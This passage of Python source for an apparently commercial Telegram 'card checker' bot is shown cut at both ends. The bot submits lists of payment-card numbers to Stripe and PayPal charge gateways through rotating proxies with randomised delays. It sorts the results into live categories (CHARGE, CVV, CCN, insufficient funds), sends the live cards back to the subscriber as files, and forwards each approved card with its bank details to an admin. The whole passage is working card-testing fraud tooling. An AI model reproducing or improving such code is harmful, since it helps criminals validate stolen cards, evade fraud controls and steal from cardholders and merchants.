            except Exception as e:
                logging.error(f"Montanadon call failed: {e}")
                charge_result_dict = {'status': 'error', 'message': str(e)}
            errors_logger.info(f"User {self.user_id} paid check for {cc}... Raw montanadon result: {json.dumps(charge_result_dict, ensure_ascii=False)}")
            gateway_card_info = charge_result_dict.get('card_info', {})
            bank = gateway_card_info.get('bank_name', "Unknown Bank")
            scheme = gateway_card_info.get('scheme', "Unknown")
            card_type = gateway_card_info.get('type', "Unknown")
            country = gateway_card_info.get('country_full_name', "Unknown Country")
            emoji = gateway_card_info.get('country_flag', "🌍")
            level = gateway_card_info.get('level', "Unknown")
            bin_format = gateway_card_info.get('bin_format', f"{cc[:6]} - {scheme} - {card_type}")
            proxy_ip = charge_result_dict.get('proxy_ip', 'Device IP')
            formatted_ip = format_ip_display(proxy_ip)
            if bank == "Unknown Bank" or scheme == "Unknown" or card_type == "Unknown":
                bin_info_fallback = get_bin_info(cc[:6])
                bank = bin_info_fallback['bank'] if bank == "Unknown Bank" else bank
                scheme = bin_info_fallback['scheme'] if scheme == "Unknown" else scheme
                card_type = bin_info_fallback['type'] if card_type == "Unknown" else card_type
                country = bin_info_fallback['country'] if country == "Unknown Country" else country
                emoji = bin_info_fallback['emoji'] if emoji == "🌍" else emoji
            self.stats['processed'] += 1
            self.update_status()
            gateway_status = charge_result_dict.get('status', 'declined')
            gateway_message = charge_result_dict.get('message', '').lower()
            self.current_result = charge_result_dict.get('message', 'Unknown')  
            result_type_from_gateway = charge_result_dict.get('result_type', '')
            result_type_for_admin = None
            is_important_result = False
            if gateway_status == 'approved':
                self.approved_cards.append(cc)
                if result_type_from_gateway == "error" or "invalid_cvc" in gateway_message:
                    msg_result = "#CCN"
                    status_emoji = "𝐢𝐧𝐯𝐚𝐥𝐢𝐝_𝐜𝐯𝐜  ❎"
                    self.stats['ccn'] += 1
                    result_type_for_admin = "CCN"
                    is_important_result = True
                elif result_type_from_gateway == "CHARGE" or "Donation confirmed" in gateway_message:
                    msg_result = "#CHARGE"
                    status_emoji = "𝐂𝐇𝐀𝐑𝐆𝐄𝐃 💸 🔥"
                    self.stats['charge'] += 1
                    result_type_for_admin = "CHARGE"
                    is_important_result = True
                elif result_type_from_gateway == "INSUFFICIENT_FUNDS" or "insufficient funds" in gateway_message:
                    msg_result = "#INSUFFICIENT_FUNDS"
                    status_emoji = "𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 𝐅𝐔𝐍𝐃𝐒  ❎"
                    self.stats['insufficient'] += 1
                    result_type_for_admin = "INSUFFICIENT_FUNDS"
                    is_important_result = True
                elif result_type_from_gateway == "EXPIRED" or "expired" in gateway_message:
                    msg_result = "#EXPIRED"
                    status_emoji = "𝐄𝐗𝐏𝐈𝐑𝐄𝐃  ❎"
                    self.stats['expired'] += 1
                    result_type_for_admin = "EXPIRED"
                    is_important_result = True
                elif result_type_from_gateway == "CVV" or "cvv" in gateway_message:
                    msg_result = "#CVV"
                    status_emoji = "𝐂𝐕𝐕 ✅"
                    self.stats['cvv'] += 1
                    result_type_for_admin = "CVV"
                    is_important_result = True
            else:
                msg_result = "#Declined"
                status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃  ❌"
                self.stats['declined'] += 1
                if gateway_message and self.is_single_card:
                    decline_reason = charge_result_dict.get('message', 'Declined')
                    if len(decline_reason) > 50:
                        decline_reason = decline_reason[:50] + "..."
                    msg_result = f"#Declined - {decline_reason}"
            send_to_user = False
            if self.is_single_card:
                send_to_user = True
            elif is_important_result:
                send_to_user = True
            if send_to_user:
                user_username = self.message_context.from_user.username
                user_display = f"@{user_username}" if user_username else f"User ID: {self.user_id}"
                sections = [
                    ("💳 CARD", cc),
                    ("✨ STATUS", status_emoji),
                    ("📝 RESULT", msg_result),
                    ("⚙️ GATEWAY", "Stripe Charge 1$ 🔥 [montanadon]"),
                    ("🌐 PROXY", f"{formatted_ip} [LIVE]"),
                    ("SEPARATOR", ""),
                    ("📊 BIN", bin_format),
                    ("🌍 COUNTRY", f"{country} - {emoji}"),
                    ("🏦 BANK", bank),
                    ("SEPARATOR", ""),
                    ("🤵 BY", user_display)
                ]
                msg_content = format_bot_message("💳 CARD CHECK RESULT", sections)
                try:
                    self.bot_instance.send_message(self.user_id, msg_content, parse_mode='HTML')
                    logging.info(f"Sent result to user {self.user_id}: {msg_result}")
                except Exception as e_send:
                    logging.error(f"Failed to send result message to {self.user_id}: {e_send}")
            if gateway_status == 'approved' and result_type_for_admin in ["CHARGE", "INSUFFICIENT_FUNDS", "CCN", "CVV"]:
                send_to_admin_charge(cc, result_type_for_admin, bank, scheme, card_type, country, emoji, "Stripe Charge 1$ 🔥 [Paid]", self.user_id, self.message_context.from_user.username or "N/A", level)
            if not self.is_single_card:
                self.update_processing_message(cc)
            delay_time = random.randint(0, 1)
            self._stop_event.wait(delay_time)
        except Exception as e:
            try:
                self.bot_instance.send_message(self.user_id, f"❌ حدث خطأ أثناء فحص البطاقة: {cc}")
            except Exception as e_send:
                 logging.error(f"Failed to notify user {self.user_id} about card processing error: {e_send}")
        return not self.is_stopped()
    def _send_summary_files(self):
        """يرسل ملفين: OTP + Approved في نهاية الفحص."""
        ts = int(time.time())

        # ✨ اسم البوابة حسب gateway_key
        gw_names = {
            'stripe_auth':     'Stripe Auth',
            'stripe_magazine': 'Stripe Magazine',
        }
        gw_name = gw_names.get(self.gateway_key, 'Stripe Auth')
        gw_slug = gw_name.lower().replace(' ', '_')

        # ─── ملف OTP ───
        if self.otp_cards:
            try:
                fname = f"otp_{gw_slug}_{self.user_id}_{ts}.txt"
                with open(fname, 'w', encoding='utf-8') as f:
                    f.write("━" * 40 + "\n")
                    f.write("        🔐  OTP CARDS\n")
                    f.write("━" * 40 + "\n\n")
                    for i, c in enumerate(self.otp_cards, 1):
                        f.write(f"  {i:>3}. {c}\n")
                    f.write("\n" + "━" * 40 + "\n")
                    f.write(f"  ⚙️  Gateway : {gw_name}\n")
                    f.write(f"  📊  Total   : {len(self.otp_cards)}\n")
                    f.write(f"  ⏱️  Time    : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                    f.write("━" * 40 + "\n")

                with open(fname, 'rb') as f:
                    self.bot_instance.send_document(
                        self.user_id, f,
                        caption=premium_emoji(
                            f"🔐 <b>OTP Cards — {gw_name}</b>\n\n"
                            f"📊 <b>{len(self.otp_cards)}</b> card(s) saved"
                        ),
                        parse_mode='HTML'
                    )
                os.remove(fname)
            except Exception as e:
                logging.error(f"[StripeChecker] OTP file send failed: {e}")

        # ─── ملف Approved ───
        if self.approved_cards:
            try:
                fname = f"approved_{gw_slug}_{self.user_id}_{ts}.txt"
                with open(fname, 'w', encoding='utf-8') as f:
                    f.write("━" * 40 + "\n")
                    f.write("        ✅  APPROVED CARDS\n")
                    f.write("━" * 40 + "\n\n")
                    for i, c in enumerate(self.approved_cards, 1):
                        f.write(f"  {i:>3}. {c}\n")
                    f.write("\n" + "━" * 40 + "\n")
                    f.write(f"  ⚙️  Gateway : {gw_name}\n")
                    f.write(f"  📊  Total   : {len(self.approved_cards)}\n")
                    f.write(f"  ⏱️  Time    : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                    f.write("━" * 40 + "\n")

                with open(fname, 'rb') as f:
                    self.bot_instance.send_document(
                        self.user_id, f,
                        caption=premium_emoji(
                            f"✅ <b>Approved Cards — {gw_name}</b>\n\n"
                            f"📊 <b>{len(self.approved_cards)}</b> card(s) saved"
                        ),
                        parse_mode='HTML'
                    )
                os.remove(fname)
            except Exception as e:
                logging.error(f"[StripeChecker] Approved file send failed: {e}")


    def run(self, cards_list):
        try:
            self.stats['total'] = len(cards_list)
            self.is_single_card = (self.stats['total'] == 1)
            self.is_first_card = True
            if self.stats['total'] == 0:
                try:
                    self.bot_instance.send_message(self.user_id, "No valid cards found to process.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'no valid cards' message to {self.user_id}: {e_send}")
                self.stop()
                return
            max_cards = 10000
            if self.stats['total'] > max_cards:
                try:
                    if hasattr(self.message_context, 'reply_to'):
                        self.message_context.reply_to(f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                    else:
                        self.bot_instance.send_message(self.user_id, f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'too many cards' message to {self.user_id}: {e_send}")
                cards_list = cards_list[:max_cards]
                self.stats['total'] = len(cards_list)
                self.is_single_card = (self.stats['total'] == 1)
            if not self.is_single_card:
                self.update_status()
                self.update_processing_message("Starting...")
            for cc in cards_list:
                if self.is_stopped():
                    try:
                        self.bot_instance.send_message(self.user_id, "Scan stopped.")
                    except Exception as e_send: 
                        logging.warning(f"Failed to send 'scan stopped' message to {self.user_id}: {e_send}")
                    break
                if not self.process_card(cc):
                    break
            send_approved_summary_file(
                self.bot_instance, self.user_id, "Stripe Charge 1$",
                self.approved_cards, force=False
            )
            if not self.is_stopped():
                try:
                    self.bot_instance.send_message(self.user_id, "<b>Scanning complete! All cards have been processed.</b>")
                except Exception as e_send:
                    logging.warning(f"Failed to send scan complete message to {self.user_id}: {e_send}")
        except Exception as e:
            logging.error(f"Error in StripeCharge.run for user {self.user_id}: {e}")
            try:
                self.bot_instance.send_message(self.user_id, "❌ An error occurred while processing your request.")
            except Exception as e_send:
                 logging.error(f"Failed to notify user {self.user_id} about run error: {e_send}")
        finally:
            unregister_checker(self.user_id, self)

class RandomChargeCardChecker:
    def __init__(self, bot_instance, user_id, message_context):
        self.bot_instance = bot_instance
        self.user_id = user_id
        self.message_context = message_context
        self._stop_event = threading.Event()
        self.stats = {
            'charge': 0, 'insufficient': 0, 'ccn': 0, 'expired': 0,
            'cvv': 0, 'declined': 0, 'total': 0, 'processed': 0
        }
        self.status_message_id = None
        self.processing_message_id = None
        self.thread = None
        self.end_time = None
        self.is_single_card = False
        self.is_first_card = True
        self.current_result = "Starting..."
        self.proxies = get_gateway_proxies(user_id, 'random_charge')
        self.approved_cards = []
    def stop(self):
        self._stop_event.set()
        self.end_time = time.time()
    def is_stopped(self):
        return self._stop_event.is_set()
    def update_status(self):
        pass
    def update_processing_message(self, cc):
        mes = types.InlineKeyboardMarkup(row_width=1)
        cm1 = types.InlineKeyboardButton(f"• {cc} | {self.current_result[:30]} •", callback_data='_u8_ignore', style="primary")
        cm2 = types.InlineKeyboardButton(f"𝐂𝐇𝐀𝐑𝐆𝐄𝐃 : [ {self.stats['charge']} ]", callback_data='_x_ignore_charge', style="success", icon_custom_emoji_id="5472030678633684592")
        cm3 = types.InlineKeyboardButton(f"𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 : [ {self.stats['insufficient']} ]", callback_data='_x_ignore_insuf', style="success", icon_custom_emoji_id="5888604607554262373")
        cm4 = types.InlineKeyboardButton(f"CCN : [ {self.stats['ccn']} ]", callback_data='_x_ignore_ccn', style="success", icon_custom_emoji_id="5472250091332993630")
        cm5 = types.InlineKeyboardButton(f"𝐄𝐗𝐏𝐈𝐑𝐄𝐃 : [ {self.stats['expired']} ]", callback_data='_x_ignore_exp', style="danger", icon_custom_emoji_id="5042112436648281096")
        cm6 = types.InlineKeyboardButton(f"CVV : [ {self.stats['cvv']} ]", callback_data='_x_ignore_cvv', style="success", icon_custom_emoji_id="5888604607554262373")
        cm7 = types.InlineKeyboardButton(f"𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 : [ {self.stats['declined']} ]", callback_data='_x_ignore_dead', style="danger", icon_custom_emoji_id="5042112436648281096")
        cm8 = types.InlineKeyboardButton(f"Remaining: [ {self.stats['total'] - self.stats['processed']} ]", callback_data='_x_ignore_rem', style="primary", icon_custom_emoji_id="5382194935057372936")
        cm9 = types.InlineKeyboardButton("Stop", callback_data=f'stop_{self.user_id}', style="danger", icon_custom_emoji_id="6084515769780013003")
        mes.add(cm1, cm2, cm3, cm4, cm5, cm6, cm7, cm8, cm9)
        text_content = premium_emoji("⏳ <b>Wait for processing...</b>\n\n👑 <b>By:</b> @WTF_Ughh\n⚙️ <b>Gateway:</b> Stripe Charge 🔥")
        try:
            if not self.processing_message_id:
                msg = self.bot_instance.send_message(self.user_id, text_content, reply_markup=mes, parse_mode='HTML')
                self.processing_message_id = msg.message_id
            else:
                self.bot_instance.edit_message_text(chat_id=self.user_id, message_id=self.processing_message_id, text=text_content, reply_markup=mes)
        except Exception as e:
            logging.warning(f"Failed to update processing message for user {self.user_id}: {e}")
            self.processing_message_id = None
    def process_card(self, cc):
        if self.is_stopped(): return
        expiry_time = get_subscription(self.user_id)
        if not expiry_time:
            try:
                self.bot_instance.send_message(self.user_id, "Your subscription has ended. Stopping scan.")
            except Exception as e_send:
                logging.warning(f"Failed to send subscription message to {self.user_id}: {e_send}")
            self.stop()
            return False
        try:
            if self.is_first_card:
                logging.info(f"First card for user {self.user_id}, adding extra delay...")
                time.sleep(random.uniform(0, 1))
                self.is_first_card = False
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                try:
                    self.bot_instance.send_message(self.user_id, "Your subscription expired during the scan. Stopping.")
                except Exception as e_send:
                     logging.warning(f"Failed to send subscription expired during scan message to {self.user_id}: {e_send}")
                remove_subscription(self.user_id)
                self.stop()
                return False
            proxy_to_use = random.choice(self.proxies) if self.proxies else ""
            try:
                charge_result_dict = mejorChargeChained(cc, proxy_str=proxy_to_use)
            except TypeError:
                charge_result_dict = mejorChargeChained(cc)
            errors_logger.info(f"User {self.user_id} paid check for {cc}... Raw mejorChargeChained result: {json.dumps(charge_result_dict, ensure_ascii=False)}")
            gateway_card_info = charge_result_dict.get('card_info', {})
            bank = gateway_card_info.get('bank_name', "Unknown Bank")
            scheme = gateway_card_info.get('scheme', "Unknown")
            card_type = gateway_card_info.get('type', "Unknown")
            country = gateway_card_info.get('country_full_name', "Unknown Country")
            emoji = gateway_card_info.get('country_flag', "🌍")
            level = gateway_card_info.get('level', "Unknown")
            bin_format = gateway_card_info.get('bin_format', f"{cc[:6]} - {scheme} - {card_type}")
            proxy_ip = charge_result_dict.get('proxy_ip', 'Device IP')
            formatted_ip = format_ip_display(proxy_ip)
            if bank == "Unknown Bank" or scheme == "Unknown" or card_type == "Unknown":
                bin_info_fallback = get_bin_info(cc[:6])
                bank = bin_info_fallback['bank'] if bank == "Unknown Bank" else bank
                scheme = bin_info_fallback['scheme'] if scheme == "Unknown" else scheme
                card_type = bin_info_fallback['type'] if card_type == "Unknown" else card_type
                country = bin_info_fallback['country'] if country == "Unknown Country" else country
                emoji = bin_info_fallback['emoji'] if emoji == "🌍" else emoji
            self.stats['processed'] += 1
            self.update_status()
            gateway_status = charge_result_dict.get('status', 'declined')
            gateway_message = charge_result_dict.get('message', '').lower()
            self.current_result = charge_result_dict.get('message', 'Unknown')  
            result_type_from_gateway = charge_result_dict.get('result_type', '')
            result_type_for_admin = None
            is_important_result = False
            if gateway_status == 'approved':
                self.approved_cards.append(cc)
                if result_type_from_gateway == "CCN" or "cvv2_failure" in gateway_message:
                    msg_result = "#CCN"
                    status_emoji = "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱  ❎"
                    self.stats['ccn'] += 1
                    result_type_for_admin = "CCN"
                    is_important_result = True
                elif result_type_from_gateway == "CHARGE" or "charge !" in gateway_message:
                    msg_result = "#CHARGE"
                    status_emoji = "𝐂𝐇𝐀𝐑𝐆𝐄𝐃 💸 🔥"
                    self.stats['charge'] += 1
                    result_type_for_admin = "CHARGE"
                    is_important_result = True
                elif result_type_from_gateway == "INSUFFICIENT_FUNDS" or "insufficient funds" in gateway_message:
                    msg_result = "#INSUFFICIENT_FUNDS"
                    status_emoji = "𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 𝐅𝐔𝐍𝐃𝐒  ❎"
                    self.stats['insufficient'] += 1
                    result_type_for_admin = "INSUFFICIENT_FUNDS"
                    is_important_result = True
                elif result_type_from_gateway == "EXPIRED" or "expired" in gateway_message:
                    msg_result = "#EXPIRED"
                    status_emoji = "𝐄𝐗𝐏𝐈𝐑𝐄𝐃  ❎"
                    self.stats['expired'] += 1
                    result_type_for_admin = "EXPIRED"
                    is_important_result = True
                else:
                    msg_result = "#CVV"
                    status_emoji = "𝐂𝐕𝐕 ✅"
                    self.stats['cvv'] += 1
                    result_type_for_admin = "CVV"
                    is_important_result = True
            else:
                msg_result = "#Declined"
                status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃  ❌"
                self.stats['declined'] += 1
                if gateway_message and self.is_single_card:
                    decline_reason = charge_result_dict.get('message', 'Declined')
                    if len(decline_reason) > 50:
                        decline_reason = decline_reason[:50] + "..."
                    msg_result = f"#Declined - {decline_reason}"
            send_to_user = False
            if self.is_single_card:
                send_to_user = True
            elif is_important_result:
                send_to_user = True
            if send_to_user:
                user_username = self.message_context.from_user.username
                user_display = f"@{user_username}" if user_username else f"User ID: {self.user_id}"
                sections = [
                    ("💳 CARD", cc),
                    ("✨ STATUS", status_emoji),
                    ("📝 RESULT", msg_result),
                    ("⚙️ GATEWAY", "Stripe Charge 1$ 🔥 [montanadon]"),
                    ("🌐 PROXY", f"{formatted_ip} [LIVE]"),
                    ("SEPARATOR", ""),
                    ("📊 BIN", bin_format),
                    ("🌍 COUNTRY", f"{country} - {emoji}"),
                    ("🏦 BANK", bank),
                    ("SEPARATOR", ""),
                    ("🤵 BY", user_display)
                ]
                msg_content = format_bot_message("💳 CARD CHECK RESULT", sections)
                try:
                    self.bot_instance.send_message(self.user_id, msg_content, parse_mode='HTML')
                    logging.info(f"Sent result to user {self.user_id}: {msg_result}")
                except Exception as e_send:
                    logging.error(f"Failed to send result message to {self.user_id}: {e_send}")
            if gateway_status == 'approved' and result_type_for_admin in ["CHARGE", "INSUFFICIENT_FUNDS", "CCN", "CVV"]:
                send_to_admin_charge(cc, result_type_for_admin, bank, scheme, card_type, country, emoji, "Stripe Charge 1$ 🔥 [Paid]", self.user_id, self.message_context.from_user.username or "N/A", level)
            if not self.is_single_card:
                self.update_processing_message(cc)
            delay_time = random.randint(5, 10)
            self._stop_event.wait(delay_time)
        except Exception as e:
            logging.error(f"Error processing card {cc} for user {self.user_id}: {e}")
            try:
                self.bot_instance.send_message(self.user_id, f"❌ حدث خطأ أثناء فحص البطاقة: {cc}")
            except Exception as e_send:
                 logging.error(f"Failed to notify user {self.user_id} about card processing error: {e_send}")
        return not self.is_stopped()
    def run(self, cards_list):
        try:
            self.stats['total'] = len(cards_list)
            self.is_single_card = (self.stats['total'] == 1)
            self.is_first_card = True
            if self.stats['total'] == 0:
                try:
                    self.bot_instance.send_message(self.user_id, "No valid cards found to process.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'no valid cards' message to {self.user_id}: {e_send}")
                self.stop()
                return
            max_cards = 100
            if self.stats['total'] > max_cards:
                try:
                    if hasattr(self.message_context, 'reply_to'):
                        self.message_context.reply_to(f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                    else:
                        self.bot_instance.send_message(self.user_id, f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'too many cards' message to {self.user_id}: {e_send}")
                cards_list = cards_list[:max_cards]
                self.stats['total'] = len(cards_list)
                self.is_single_card = (self.stats['total'] == 1)
            if not self.is_single_card:
                self.update_status()
                self.update_processing_message("Starting...")
            for cc in cards_list:
                if self.is_stopped():
                    try:
                        self.bot_instance.send_message(self.user_id, "Scan stopped.")
                    except Exception as e_send: 
                        logging.warning(f"Failed to send 'scan stopped' message to {self.user_id}: {e_send}")
                    break
                if not self.process_card(cc):
                    break
            send_approved_summary_file(
                self.bot_instance, self.user_id, "Stripe Charge (Random)",
                self.approved_cards, force=False
            )
            if not self.is_stopped():
                try:
                    self.bot_instance.send_message(self.user_id, "<b>Scanning complete! All cards have been processed.</b>")
                except Exception as e_send:
                    logging.warning(f"Failed to send scan complete message to {self.user_id}: {e_send}")
        except Exception as e:
            logging.error(f"Error in ChargeCardChecker.run for user {self.user_id}: {e}")
            try:
                self.bot_instance.send_message(self.user_id, "❌ An error occurred while processing your request.")
            except Exception as e_send:
                 logging.error(f"Failed to notify user {self.user_id} about run error: {e_send}")
        finally:
            unregister_checker(self.user_id, self)   
class MontanaCardChecker:
    def __init__(self, bot_instance, user_id, message_context):
        self.bot_instance = bot_instance
        self.user_id = user_id
        self.message_context = message_context
        self._stop_event = threading.Event()
        self.msg_lock = threading.Lock()
        self.stats = {
            'charge': 0, 'insufficient': 0, 'ccn': 0, 'expired': 0,
            'cvv': 0, 'declined': 0, 'total': 0, 'processed': 0
        }
        self.status_message_id = None
        self.processing_message_id = None
        self.thread = None
        self.end_time = None
        self.is_single_card = False
        self.is_first_card = True
        self.current_result = "Starting..."
        self.proxies = get_gateway_proxies(user_id, 'montana')
        self.approved_cards = []
    def stop(self):
        self._stop_event.set()
        self.end_time = time.time()
    def is_stopped(self):
        return self._stop_event.is_set()
    def update_status(self):
        pass
    def update_processing_message(self, cc):
        mes = types.InlineKeyboardMarkup(row_width=1)
        cm1 = types.InlineKeyboardButton(f"• {cc} | {self.current_result[:30]} •", callback_data='_u8_ignore', style="primary")
        cm2 = types.InlineKeyboardButton(f"𝐂𝐇𝐀𝐑𝐆𝐄𝐃 : [ {self.stats['charge']} ]", callback_data='_x_ignore_charge', style="success", icon_custom_emoji_id="5472030678633684592")
        cm3 = types.InlineKeyboardButton(f"𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 : [ {self.stats['insufficient']} ]", callback_data='_x_ignore_insuf', style="success", icon_custom_emoji_id="5888604607554262373")
        cm4 = types.InlineKeyboardButton(f"CCN : [ {self.stats['ccn']} ]", callback_data='_x_ignore_ccn', style="success", icon_custom_emoji_id="5472250091332993630")
        cm5 = types.InlineKeyboardButton(f"𝐄𝐗𝐏𝐈𝐑𝐄𝐃 : [ {self.stats['expired']} ]", callback_data='_x_ignore_exp', style="danger", icon_custom_emoji_id="5042112436648281096")
        cm6 = types.InlineKeyboardButton(f"CVV : [ {self.stats['cvv']} ]", callback_data='_x_ignore_cvv', style="success", icon_custom_emoji_id="5888604607554262373")
        cm7 = types.InlineKeyboardButton(f"𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 : [ {self.stats['declined']} ]", callback_data='_x_ignore_dead', style="danger", icon_custom_emoji_id="5042112436648281096")
        cm8 = types.InlineKeyboardButton(f"Remaining: [ {self.stats['total'] - self.stats['processed']} ]", callback_data='_x_ignore_rem', style="primary", icon_custom_emoji_id="5382194935057372936")
        cm9 = types.InlineKeyboardButton("Stop", callback_data=f'stop_{self.user_id}', style="danger", icon_custom_emoji_id="6084515769780013003")
        mes.add(cm1, cm2, cm3, cm4, cm5, cm6, cm7, cm8, cm9)
        text_content = premium_emoji("⏳ <b>Wait for processing...</b>\n\n👑 <b>By:</b> @WTF_Ughh\n⚙️ <b>Gateway:</b> Paypal Custom 💰")
        try:
            if not self.processing_message_id:
                msg = self.bot_instance.send_message(self.user_id, text_content, reply_markup=mes, parse_mode='HTML')
                self.processing_message_id = msg.message_id
            else:
                self.bot_instance.edit_message_text(chat_id=self.user_id, message_id=self.processing_message_id, text=text_content, reply_markup=mes)
        except Exception as e:
            logging.warning(f"Failed to update processing message for user {self.user_id}: {e}")
            self.processing_message_id = None
    def process_card(self, cc):
        if self.is_stopped(): return
        expiry_time = get_subscription(self.user_id)
        if not expiry_time:
            try:
                self.bot_instance.send_message(self.user_id, "Your subscription has ended. Stopping scan.")
            except Exception as e_send:
                logging.warning(f"Failed to send subscription message to {self.user_id}: {e_send}")
            self.stop()
            return False
        try:
            if self.is_first_card:
                logging.info(f"First card for user {self.user_id}, adding extra delay...")
                time.sleep(random.uniform(0, 1))
                self.is_first_card = False
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                try:
                    self.bot_instance.send_message(self.user_id, "Your subscription expired during the scan. Stopping.")
                except Exception as e_send:
                     logging.warning(f"Failed to send subscription expired during scan message to {self.user_id}: {e_send}")
                remove_subscription(self.user_id)
                self.stop()
                return False            
            gateway = random.choice([mon1, mon2, mon3])
            proxy_to_use = random.choice(self.proxies) if self.proxies else ""
            try:
                charge_result_dict = gateway(ccx=cc, proxy_str=proxy_to_use)
            except TypeError:
                charge_result_dict = gateway(ccx=cc)
            proxy_used = charge_result_dict.get('proxy_ip', 'Direct Connection')
            print(f"Using gateway: {gateway.__name__} (IP: {proxy_used})")
            errors_logger.info(f"User {self.user_id} direct check for {cc}... Raw result: {json.dumps(charge_result_dict, ensure_ascii=False)}")
            gateway_card_info = charge_result_dict.get('card_info', {})
            bank = gateway_card_info.get('bank_name', "Unknown Bank")
            scheme = gateway_card_info.get('scheme', "Unknown")
            card_type = gateway_card_info.get('type', "Unknown")
            country = gateway_card_info.get('country_full_name', "Unknown Country")
            emoji = gateway_card_info.get('country_flag', "🌍")
            level = gateway_card_info.get('level', "Unknown")
            bin_format = gateway_card_info.get('bin_format', f"{cc[:6]} - {scheme} - {card_type}")
            if bank == "Unknown Bank" or scheme == "Unknown" or card_type == "Unknown":
                bin_info_fallback = get_bin_info(cc[:6])
                bank = bin_info_fallback['bank'] if bank == "Unknown Bank" else bank
                scheme = bin_info_fallback['scheme'] if scheme == "Unknown" else scheme
                card_type = bin_info_fallback['type'] if card_type == "Unknown" else card_type
                country = bin_info_fallback['country'] if country == "Unknown Country" else country
                emoji = bin_info_fallback['emoji'] if emoji == "🌍" else emoji
            self.stats['processed'] += 1
            self.update_status()
            gateway_status = charge_result_dict.get('status', 'declined')
            gateway_message = charge_result_dict.get('message', '').lower()
            self.current_result = charge_result_dict.get('message', 'Unknown')  
            result_type_from_gateway = charge_result_dict.get('result_type', '')
            result_type_for_admin = None
            is_important_result = False
            if gateway_status == 'approved':
                self.approved_cards.append(cc)
                if result_type_from_gateway == "CCN" or "cvv2_failure" in gateway_message:
                    msg_result = "#CCN"
                    status_emoji = "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱  ❎"
                    self.stats['ccn'] += 1
                    result_type_for_admin = "CCN"
                    is_important_result = True
                elif result_type_from_gateway == "CHARGE" or "charge !" in gateway_message:
                    msg_result = "#CHARGE"
                    status_emoji = "𝐂𝐇𝐀𝐑𝐆𝐄𝐃 💸 🔥"
                    self.stats['charge'] += 1
                    result_type_for_admin = "CHARGE"
                    is_important_result = True
                elif result_type_from_gateway == "INSUFFICIENT_FUNDS" or "insufficient funds" in gateway_message:
                    msg_result = "#INSUFFICIENT_FUNDS"
                    status_emoji = "𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 𝐅𝐔𝐍𝐃𝐒  ✅"
                    self.stats['insufficient'] += 1
                    result_type_for_admin = "INSUFFICIENT_FUNDS"
                    is_important_result = True
                elif result_type_from_gateway == "EXPIRED" or "expired" in gateway_message:
                    msg_result = "#EXPIRED"
                    status_emoji = "𝐄𝐗𝐏𝐈𝐑𝐄𝐃  ❎"
                    self.stats['expired'] += 1
                    result_type_for_admin = "EXPIRED"
                    is_important_result = True
                else:
                    msg_result = "#CVV"
                    status_emoji = "𝐂𝐕𝐕 ✅"
                    self.stats['cvv'] += 1
                    result_type_for_admin = "CVV"
                    is_important_result = True
            else:
                msg_result = "#Declined"
                status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃  ❌"
                self.stats['declined'] += 1
                if gateway_message and self.is_single_card:
                    decline_reason = charge_result_dict.get('message', 'Declined')
                    if len(decline_reason) > 50:
                        decline_reason = decline_reason[:50] + "..."
                    msg_result = f"#Declined - {decline_reason}"
            send_to_user = False
            if self.is_single_card:
                send_to_user = True
            elif is_important_result:
                send_to_user = True
            if send_to_user:
                user_username = self.message_context.from_user.username
                user_display = f"@{user_username}" if user_username else f"User ID: {self.user_id}"
                gate_name = f"Mejor Charge 1$ [{gateway.__name__}]"
                sections = [
                    ("💳 CARD", cc),
                    ("✨ STATUS", status_emoji),
                    ("📝 RESULT", msg_result),
                    ("⚙️ GATEWAY", gate_name),
                    ("🌐 IP", f"{format_ip_display(proxy_used)} [LIVE]"),
                    ("SEPARATOR", ""),
                    ("📊 BIN", bin_format),
                    ("🌍 COUNTRY", f"{country} - {emoji}"),
                    ("🏦 BANK", bank),
                    ("SEPARATOR", ""),
                    ("🤵 BY", user_display)
                ]
                msg_content = format_bot_message("💳 CARD CHECK RESULT", sections)
                try:
                    self.bot_instance.send_message(self.user_id, msg_content, parse_mode='HTML')
                    logging.info(f"Sent result to user {self.user_id}: {msg_result}")
                except Exception as e_send:
                    logging.error(f"Failed to send result message to {self.user_id}: {e_send}")
            if gateway_status == 'approved' and result_type_for_admin in ["CHARGE", "INSUFFICIENT_FUNDS", "CCN", "CVV"]:
                send_to_admin_charge(cc, result_type_for_admin, bank, scheme, card_type, country, emoji, "Paypal 1$ 🔥 [Paid]", self.user_id, self.message_context.from_user.username or "N/A", level)
            if not self.is_single_card:
                self.update_processing_message(cc)
            delay_time = random.randint(1, 2)
            self._stop_event.wait(delay_time)
        except Exception as e:
            traceback.print_exc()   
            try:
                self.bot_instance.send_message(self.user_id, f"❌ حدث خطأ أثناء فحص البطاقة: {cc}")
            except Exception as e_send:
